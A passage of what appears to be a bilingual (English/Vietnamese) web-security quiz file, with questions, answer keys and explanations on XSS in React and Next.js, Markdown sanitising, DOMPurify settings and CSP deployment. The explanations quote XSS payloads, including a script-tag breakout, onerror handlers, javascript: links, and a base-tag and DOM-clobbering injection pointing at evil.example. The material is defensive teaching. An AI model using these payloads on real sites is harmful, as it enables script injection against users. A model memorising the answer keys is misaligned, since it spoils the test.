            "question": "During a Next.js App Router (SSR) code review, you see two lines on a product page: (1) <div {...apiMeta.extraProps}>...</div> and (2) <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: JSON.stringify(product) }} />. The author claims both are safe because apiMeta and product come from JSON.parse() of database columns and JSON.stringify() produces valid JSON. What can an attacker still inject?|||Khi review mã trang sản phẩm Next.js App Router (SSR), bạn thấy hai dòng: (1) <div {...apiMeta.extraProps}>...</div> và (2) <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: JSON.stringify(product) }} />. Tác giả bảo cả hai đều an toàn vì apiMeta và product đọc qua JSON.parse() từ CSDL còn JSON.stringify() luôn xuất JSON hợp lệ. Kẻ xấu vẫn chèn được gì?",
            "options": [
              "Neither line is exploitable because JSON.parse() cannot produce React's $$typeof Symbol, which causes React to automatically drop dangerouslySetInnerHTML, event handlers, and </script> strings from every parsed object.|||Cả hai dòng đều không khai thác được vì JSON.parse() không tạo ra được Symbol $$typeof của React, khiến React tự động loại bỏ dangerouslySetInnerHTML, sự kiện và chuỗi </script> khỏi mọi object đã parse.",
              "Only line (1) is risky; in Node.js, JSON.stringify() escapes < and > into \\u003c and \\u003e by default, so embedding JSON.stringify(product) inside <script type=\"application/ld+json\"> cannot break out of the script tag.|||Chỉ dòng (1) có rủi ro; trên Node.js, JSON.stringify() mặc định đã thoát < và > thành \\u003c và \\u003e nên nhúng JSON.stringify(product) vào thẻ <script type=\"application/ld+json\"> không bao giờ vỡ thẻ script được.",
              "Untrusted extraProps can inject raw HTML, and JSON.stringify leaves a closing script tag intact. Allowlist props and escape < in JSON.|||Chỉ nhận prop cho phép để tránh chèn HTML và thoát ký tự < trong JSON để tránh đóng thẻ script sớm.",
              "Keeping both lines unchanged while moving dangerouslySetInnerHTML inside a client-side useEffect hook fixes both vulnerabilities, because React strips raw HTML strings and spread props once hydration finishes.|||Giữ nguyên cả hai dòng nhưng chuyển dangerouslySetInnerHTML vào hook useEffect phía trình duyệt sẽ vá cả hai lỗ hổng, vì React tự gỡ bỏ chuỗi HTML thô và prop trải ra sau khi hoàn tất hydration."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "(1) React's $$typeof Symbol only stops a raw JSON object from impersonating a React Element when rendered as a child ({obj}); spreading an untrusted object into JSX props (<div {...apiMeta.extraProps}>) still lets an attacker supply dangerouslySetInnerHTML: { __html: \"...\" }, onClick, or even arbitrary SSR attribute names (the bug class behind React CVE-2018-6341). Always pick an explicit allowlist of safe props. (2) JSON.stringify() does NOT escape < or >. Because the browser's HTML parser scans for the literal closing tag </script> before reading the JSON content, a product name containing </script><script>alert(1)</script> breaks straight out of the JSON-LD block and executes. The mandatory fix is escaping < to \\u003c so the HTML parser can never see </script> and close the tag early. Escaping >, &, and the line-separator characters U+2028/U+2029 is only an extra defense-in-depth layer — because application/ld+json is data rather than executed JavaScript, U+2028/U+2029 only matter when the same serializer helper could also embed JSON into a real executable JS context (where older pre-ES2019 JS parsers treated them as string-breaking line terminators).|||(1) dấu hiệu Symbol $$typeof của React chỉ chặn một object JSON giả mạo thành React Element khi render làm con ({obj}); còn trải thẳng object chưa tin cậy vào prop JSX (<div {...apiMeta.extraProps}>) vẫn cho kẻ xấu tuồn dangerouslySetInnerHTML: { __html: \"...\" }, onClick, thậm chí tên thuộc tính bất kỳ lúc SSR (đúng họ lỗi của React CVE-2018-6341). Bắt buộc phải nhặt rõ từng prop hợp lệ theo danh sách trắng. (2) JSON.stringify() KHÔNG thoát dấu < hay >. Vì bộ phân tích HTML của trình duyệt quét tìm đúng chuỗi đóng thẻ </script> trước cả khi đọc nội dung JSON, một tên sản phẩm chứa </script><script>alert(1)</script> sẽ cắt ngang khối JSON-LD để mở thẻ script mới và chạy ngay. Chốt bắt buộc là thoát < thành \\u003c để trình duyệt không bao giờ thấy chuỗi đóng thẻ sớm. Thoát thêm >, & và hai ký tự ngắt dòng U+2028/U+2029 chỉ là lớp bảo vệ thêm — do khối application/ld+json chỉ là dữ liệu chứ không thực thi như JS, U+2028/U+2029 chỉ cần khi cùng chuỗi (hoặc cùng hàm tiện ích) có thể được nhúng vào ngữ cảnh JavaScript thật (nơi các parser JS cũ trước ES2019 coi chúng là ký tự xuống dòng phá vỡ chuỗi)."
          },
          {
            "question": "A blog backend processes user-submitted Markdown in four steps: (1) strip <script> tags with rawMd.replace(/<script[^>]*>.*?<\\/script>/gi, \"\"); (2) run DOMPurify.sanitize() on the raw Markdown; (3) render Markdown to HTML with marked.parse(); (4) replace {{BADGE}} with <span class=\"badge\">${userBadge}</span>. Why is this pipeline still vulnerable to XSS, and what is the right order?|||Một backend blog xử lý bài viết Markdown của người dùng qua 4 bước: (1) xoá thẻ <script> bằng rawMd.replace(/<script[^>]*>.*?<\\/script>/gi, \"\"); (2) chạy DOMPurify.sanitize() trên chuỗi Markdown thô; (3) chuyển Markdown sang HTML bằng marked.parse(); (4) thay {{BADGE}} bằng <span class=\"badge\">${userBadge}</span>. Vì sao đường ống này vẫn hở XSS, và thứ tự đúng là gì?",
            "options": [
              "Render Markdown before sanitising the HTML and leave the result unchanged.|||Chuyển Markdown sang HTML rồi làm sạch và giữ nguyên kết quả.",
              "Steps (2) and (3) are already in the right order so the stored Markdown stays clean; the only flaw is that Step (1)'s regex lacks the dotAll (s) flag to match multiline <script> blocks before DOMPurify runs.|||Bước (2) và (3) đã đúng thứ tự để giữ dữ liệu Markdown sạch; lỗi duy nhất là regex ở Bước (1) thiếu cờ dotAll (s) để khớp các khối <script> xuống nhiều dòng trước khi DOMPurify chạy.",
              "CommonMark and GitHub Flavored Markdown forbid raw HTML by default, so Steps (1) and (2) are unnecessary — calling marked.parse(rawMd, { sanitize: true }) is the current built-in defence recommended by marked.|||CommonMark và GitHub Flavored Markdown mặc định cấm HTML thô, nên Bước (1) và (2) đều thừa — chỉ cần gọi marked.parse(rawMd, { sanitize: true }) là đủ theo cơ chế tích hợp khuyến nghị hiện nay của marked.",
              "Running escapeHtml() on the HTML output returned by marked.parse() before saving is the best fix, because it preserves bold, headings, and links while neutralizing every event handler and javascript: URL automatically.|||Chạy hàm escapeHtml() lên toàn bộ HTML do marked.parse() trả về trước khi lưu là cách vá tối ưu, vì nó vẫn giữ nguyên chữ đậm, tiêu đề và liên kết trong khi tự vô hiệu hoá mọi event handler và URL javascript:."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "This pipeline commits three classic errors from Lesson 2.3. First, regex blacklists are effortlessly bypassed by nested tags (<scr<script></script>ipt>) and non-script event handlers (<img src=x onerror=...>, <details open ontoggle=...>). Second, sanitising BEFORE converting Markdown fails because pure Markdown syntax like [Download](javascript:alert(1)) has no HTML tags yet — marked.parse() generates the dangerous <a href=\"javascript:...\"> AFTER DOMPurify already finished! Third, mutating HTML after sanitisation ({{BADGE}} string replacement) can re-inject raw HTML if userBadge is untrusted (or distort tag boundaries). The invariant is strict: render Markdown → HTML first, sanitise the final HTML with DOMPurify or sanitize-html, and treat the result as immutable.|||Đường ống này mắc đủ 3 lỗi kinh điển của Bài 2.3. Thứ nhất, regex danh sách đen bị vượt qua dễ dàng bằng thẻ lồng (<scr<script></script>ipt>) và các thẻ không phải script (<img src=x onerror=...>, <details open ontoggle=...>). Thứ hai, làm sạch TRƯỚC khi chuyển Markdown bị lọt vì cú pháp thuần Markdown như [Tải về](javascript:alert(1)) lúc đó chưa hề có thẻ HTML — marked.parse() sẽ tự sinh ra thẻ <a href=\"javascript:...\"> độc hại SAU KHI DOMPurify đã chạy xong! Thứ ba, sửa chuỗi HTML sau khi làm sạch (thay {{BADGE}}) có thể bơm lại HTML sống nếu userBadge chưa tin cậy. Quy tắc bất biến là: render Markdown → HTML trước, làm sạch HTML thành phẩm bằng DOMPurify hoặc sanitize-html, rồi tuyệt đối không sửa chuỗi HTML nữa."
          },
          {
            "question": "To support diagrams and custom anchor links in a rich-text forum, a team adds svg, math, and style to DOMPurify's ALLOWED_TAGS, keeps raw id and name in ALLOWED_ATTR, turns on ALLOW_UNKNOWN_PROTOCOLS: true, and leaves DOMPurify pinned to an old 2.0.x release. Which vulnerabilities did they open?|||Để hỗ trợ sơ đồ và liên kết neo trong trình soạn thảo diễn đàn, một nhóm thêm svg, math và style vào ALLOWED_TAGS của DOMPurify, giữ nguyên thuộc tính id và name thô trong ALLOWED_ATTR, bật ALLOW_UNKNOWN_PROTOCOLS: true và giữ nguyên DOMPurify ở bản cũ 2.0.x. Họ vừa mở ra những rủi ro nào?",
            "options": [
              "None — as long as <script> and onload are excluded from ALLOWED_TAGS and ALLOWED_ATTR, DOMPurify guarantees zero XSS bypasses regardless of library version, foreign namespaces, or id/name attributes.|||Không có rủi ro nào — miễn đã loại <script> và onload khỏi ALLOWED_TAGS và ALLOWED_ATTR thì DOMPurify bảo đảm không thể bị vượt qua bất kể phiên bản, không gian tên ngoại lai hay thuộc tính id/name.",
              "Keeping raw id and name only affects CSS layout, and ALLOW_UNKNOWN_PROTOCOLS: true is harmless because modern browsers refuse to dispatch any link whose URL scheme is not http: or https:.|||Giữ nguyên id và name thô chỉ ảnh hưởng bố cục CSS, còn ALLOW_UNKNOWN_PROTOCOLS: true là vô hại vì các trình duyệt hiện đại từ chối mở mọi đường link có giao thức khác http: hoặc https:.",
              "Update DOMPurify, restrict foreign tags and schemes, and isolate id/name to prevent DOM clobbering.|||Cập nhật DOMPurify, hạn chế thẻ ngoại lai và scheme, cô lập id/name để tránh DOM clobbering.",
              "Replacing DOMPurify with sanitize-html using the exact same svg, math, id, and name allowlist eliminates both mXSS and DOM Clobbering automatically, because htmlparser2 implements the exact same parsing tree as Chromium and Firefox.|||Đổi DOMPurify sang sanitize-html với đúng y nguyên danh sách cho phép svg, math, id và name sẽ triệt tiêu tự động cả mXSS lẫn DOM Clobbering, vì htmlparser2 dựng cây phân tích giống hệt Chromium và Firefox."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "Foreign namespaces (<svg>, <math>) combined with <style> and an unpatched DOMPurify (< 2.0.17) are the exact ingredients behind Mutation XSS (CVE-2020-26870), where HTML looks benign during sanitisation but re-parses into executable script inside the browser due to HTML/MathML namespace confusion. Allowing unprefixed id and name enables DOM Clobbering — an attacker injects <a id=\"APP_CONFIG\" href=\"https://evil.example\"> so application JS reading window.APP_CONFIG gets the attacker's DOM node instead (mitigate by stripping id/name or setting SANITIZE_NAMED_PROPS: true). Finally, while DOMPurify still separately blocks javascript:/data:, enabling ALLOW_UNKNOWN_PROTOCOLS: true breaks the strict URI allowlist and lets exotic custom schemes (like intent: or ms-excel:) pass through.|||Các không gian tên ngoại lai (<svg>, <math>) kết hợp với <style> trên bản DOMPurify cũ (< 2.0.17) chính là điều kiện gây ra Mutation XSS (CVE-2020-26870), nơi mã HTML nhìn vô hại lúc lọc nhưng khi trình duyệt phân tích lại thì biến hình thành mã chạy do nhầm lẫn không gian tên HTML/MathML. Giữ id và name không tiền tố mở cửa cho DOM Clobbering — kẻ xấu chèn <a id=\"APP_CONFIG\" href=\"https://evil.example\"> khiến mã JS đọc window.APP_CONFIG nhận nhầm nút DOM của kẻ xấu (phòng bằng cách xoá id/name hoặc bật SANITIZE_NAMED_PROPS: true). Cuối cùng, dù DOMPurify vẫn chặn riêng javascript:/data:, bật ALLOW_UNKNOWN_PROTOCOLS: true phá vỡ danh sách trắng giao thức và để lọt các scheme lạ như intent: hay ms-excel:."
          },
          {
            "question": "A developer tests two Content-Security-Policy headers: Version A is \"default-src 'self'; script-src 'self' https://cdn.jsdelivr.net 'unsafe-inline'\" and Version B is \"default-src 'self'; script-src 'nonce-STATIC_BOOT_TOKEN' 'strict-dynamic'; object-src 'none'\" (reusing one nonce generated once at server startup, with no base-uri directive). Why do BOTH headers still fail to block XSS reliably, and how do you fix Version B?|||Một lập trình viên thử hai header Content-Security-Policy: Bản A là \"default-src 'self'; script-src 'self' https://cdn.jsdelivr.net 'unsafe-inline'\" và Bản B là \"default-src 'self'; script-src 'nonce-STATIC_BOOT_TOKEN' 'strict-dynamic'; object-src 'none'\" (dùng lại một nonce sinh một lần lúc khởi động server và thiếu chỉ thị base-uri). Vì sao CẢ HAI bản vẫn không chặn XSS vững vàng, và sửa Bản B thế nào?",
            "options": [
              "Version A is already strong because placing 'self' first overrides 'unsafe-inline', whereas Version B fails only because 'strict-dynamic' prevents browsers from loading any external HTTPS scripts at all.|||Bản A đã đủ mạnh vì đặt 'self' đứng trước sẽ ghi đè 'unsafe-inline', còn Bản B chỉ hỏng vì 'strict-dynamic' cấm trình duyệt tải mọi tệp script qua HTTPS bên ngoài.",
              "Version B is already safe because default-src 'self' automatically sets base-uri 'self' and frame-ancestors 'self', and reusing one 128-bit nonce across requests stays secure until the next server restart.|||Bản B đã an toàn vì default-src 'self' tự động áp luôn base-uri 'self' và frame-ancestors 'self', còn dùng lại một nonce 128-bit giữa các request vẫn bảo mật tới lần khởi động lại tiếp theo.",
              "Both headers simply need 'unsafe-eval' added to script-src so modern bundlers and dynamic imports can run safely without requiring per-request nonces, SHA-256 hashes, or a separate base-uri directive.|||Cả hai header chỉ cần thêm 'unsafe-eval' vào script-src để các công cụ đóng gói và nạp động hiện đại chạy an toàn mà không cần sinh nonce mỗi request, mã băm SHA-256 hay chỉ thị base-uri riêng.",
              "Version A's 'unsafe-inline' and CDN allowlist are bypassable (JSONP/gadgets); Version B leaks a static nonce and omits base-uri (uncovered by default-src) — generate a fresh 128-bit nonce per response and add base-uri 'none'.|||'unsafe-inline' và allowlist CDN ở Bản A dễ bị vượt (JSONP/gadget); Bản B lộ nonce tĩnh và thiếu base-uri (default-src không bao phủ) — hãy sinh nonce 128-bit mới mỗi phản hồi (không cache) và thêm base-uri 'none'."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "In Version A, 'unsafe-inline' without a nonce or hash lets any injected <script> or <img onerror> run freely, and host allowlists covering public CDNs (or 'self' with user uploads) are routinely bypassed using JSONP callbacks or script gadgets (the key finding of Google's ACM CCS 2016 study). In Version B, two classic Strict CSP bugs remain: (1) a nonce generated once at boot (or cached by Nginx/CDN) is no longer secret — an attacker reads it from one response and injects <script nonce=\"STATIC_BOOT_TOKEN\">; (2) default-src NEVER falls back to base-uri, form-action, or frame-ancestors, so an attacker can inject <base href=\"https://evil.example/\"> to redirect your own relative <script src=\"/app.js\" nonce=\"...\"> (which still carries the valid nonce!) to an attacker-controlled server. Generate a fresh 128-bit crypto.randomBytes(16) nonce per dynamic response (never cache it; use SHA-256 hashes for static pages) and explicitly set base-uri 'none', object-src 'none', and frame-ancestors 'none'.|||Ở Bản A, 'unsafe-inline' đứng không kèm nonce/hash cho phép mọi <script> hay <img onerror> chèn vào chạy tự do, còn danh sách tên miền mở tới CDN công cộng (hoặc 'self' có tải tệp) thường bị vượt qua qua JSONP hoặc script gadget (kết luận trọng tâm của nghiên cứu Google tại ACM CCS 2016). Ở Bản B vẫn còn hai lỗi Strict CSP kinh điển: (1) nonce sinh một lần lúc khởi động (hoặc bị Nginx/CDN lưu cache) không còn bí mật — kẻ xấu đọc từ một response rồi nhét <script nonce=\"STATIC_BOOT_TOKEN\">; (2) default-src KHÔNG BAO GIỜ tự áp cho base-uri, form-action hay frame-ancestors, nên kẻ xấu chèn <base href=\"https://evil.example/\"> để bẻ lái chính thẻ <script src=\"/app.js\" nonce=\"...\"> của bạn (vốn vẫn mang nonce đúng!) sang tải mã từ máy chủ kẻ xấu. Hãy sinh nonce 128-bit mới bằng crypto.randomBytes(16) cho từng trang động (tuyệt đối không cache; trang tĩnh thì dùng mã băm SHA-256) và khai báo tường minh base-uri 'none', object-src 'none' và frame-ancestors 'none'."
          },
          {
            "question": "Your team is rolling out Strict CSP on a production Next.js + Express app behind Nginx. On staging, Nginx sends a static \"Content-Security-Policy: default-src 'self'; script-src 'self'\" in server {}, Express also sends a dynamic nonce CSP header, and inside location /assets/ { add_header Cache-Control \"public, max-age=3600\"; } the CSP header vanishes completely. What happened, and what is the right rollout strategy?|||Nhóm bạn đang triển khai Strict CSP cho ứng dụng Next.js + Express chạy sau Nginx. Trên bản thử nghiệm (staging), khối server {} của Nginx gửi sẵn header tĩnh \"Content-Security-Policy: default-src 'self'; script-src 'self'\", Express lại gửi thêm header CSP nonce động, còn trong khối location /assets/ { add_header Cache-Control \"public, max-age=3600\"; } thì header CSP biến mất hoàn toàn. Chuyện gì đã xảy ra, và chiến lược triển khai đúng là gì?",
            "options": [
              "Browsers combine multiple Content-Security-Policy headers with a logical OR (the looser policy wins), so keeping both Nginx and Express headers active is the safest fallback during rollout.|||Trình duyệt gộp nhiều header Content-Security-Policy bằng phép HOẶC (chính sách lỏng hơn thắng), nên giữ đồng thời cả header của Nginx lẫn Express là phương án dự phòng an toàn nhất khi triển khai.",
              "Both policies apply and location headers replace inherited ones. Assign one CSP owner and verify the rollout in Report-Only mode.|||Cả hai chính sách đều áp dụng và header của location thay thế header kế thừa. Giao CSP cho một tầng và kiểm tra bằng Report-Only.",
              "Switching directly to Enforce mode in production is safer than using Content-Security-Policy-Report-Only, because browsers ignore Report-Only headers unless 'unsafe-inline' and upgrade-insecure-requests are enabled.|||Bật thẳng chế độ Enforce trên production an toàn hơn dùng Content-Security-Policy-Report-Only, vì trình duyệt bỏ qua header Report-Only trừ khi đã bật kèm 'unsafe-inline' và upgrade-insecure-requests.",
              "Sending one global Nginx CSP header removes the need for Subresource Integrity (integrity=) on third-party checkout scripts, because CSP automatically verifies the cryptographic hash of every external script before execution.|||Gửi một header CSP chung ở Nginx sẽ bỏ được nhu cầu dùng Subresource Integrity (integrity=) cho script thanh toán bên thứ ba, vì CSP tự động kiểm tra mã băm mật mã của mọi script ngoài trước khi chạy."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "When a response carries two Content-Security-Policy headers, the browser enforces their INTERSECTION — a script must satisfy BOTH headers, so Nginx's static script-src 'self' breaks Next.js/Express dynamic scripts even when Express attached a valid nonce + 'strict-dynamic'. Separately, Nginx's well-known add_header inheritance trap means declaring ANY add_header (such as Cache-Control) inside a location block silently wipes all add_header directives inherited from server {} without warning! Assign exactly one CSP owner per route (Next.js/Express for dynamic nonced pages; Nginx with the 'always' flag for static routes), verify every route with curl -I, and roll out in phases using Content-Security-Policy-Report-Only + report-to/report-uri (rate-limiting /api/csp-report, stripping sensitive query tokens from document-uri, and filtering chrome-extension:// noise) before enforcing.|||Khi một response mang hai header Content-Security-Policy, trình duyệt áp phần GIAO của cả hai — mọi script phải thoả ĐỒNG THỜI cả hai chính sách, nên header tĩnh script-src 'self' của Nginx sẽ chặn hỏng cả các script hợp lệ đã gắn nonce + 'strict-dynamic' của Next.js/Express. Ngoài ra, bẫy kế thừa nổi tiếng của Nginx khiến chỉ cần đặt bất kỳ dòng add_header nào (như Cache-Control) trong khối location thì toàn bộ add_header ở khối server {} cha bị xoá sạch âm thầm không báo lỗi! Hãy giao đúng một nơi làm chủ CSP cho mỗi route (Next.js/Express lo trang động có nonce; Nginx kèm cờ always lo trang tĩnh), kiểm từng đường dẫn bằng curl -I, và triển khai dần bằng Content-Security-Policy-Report-Only + report-to/report-uri (giới hạn tần suất /api/csp-report, che token nhạy cảm khỏi document-uri, lọc nhiễu chrome-extension://) tới khi lỗi hợp lệ về 0 rồi mới bật Enforce."
          }
        ]
      },
    },
  ],
};
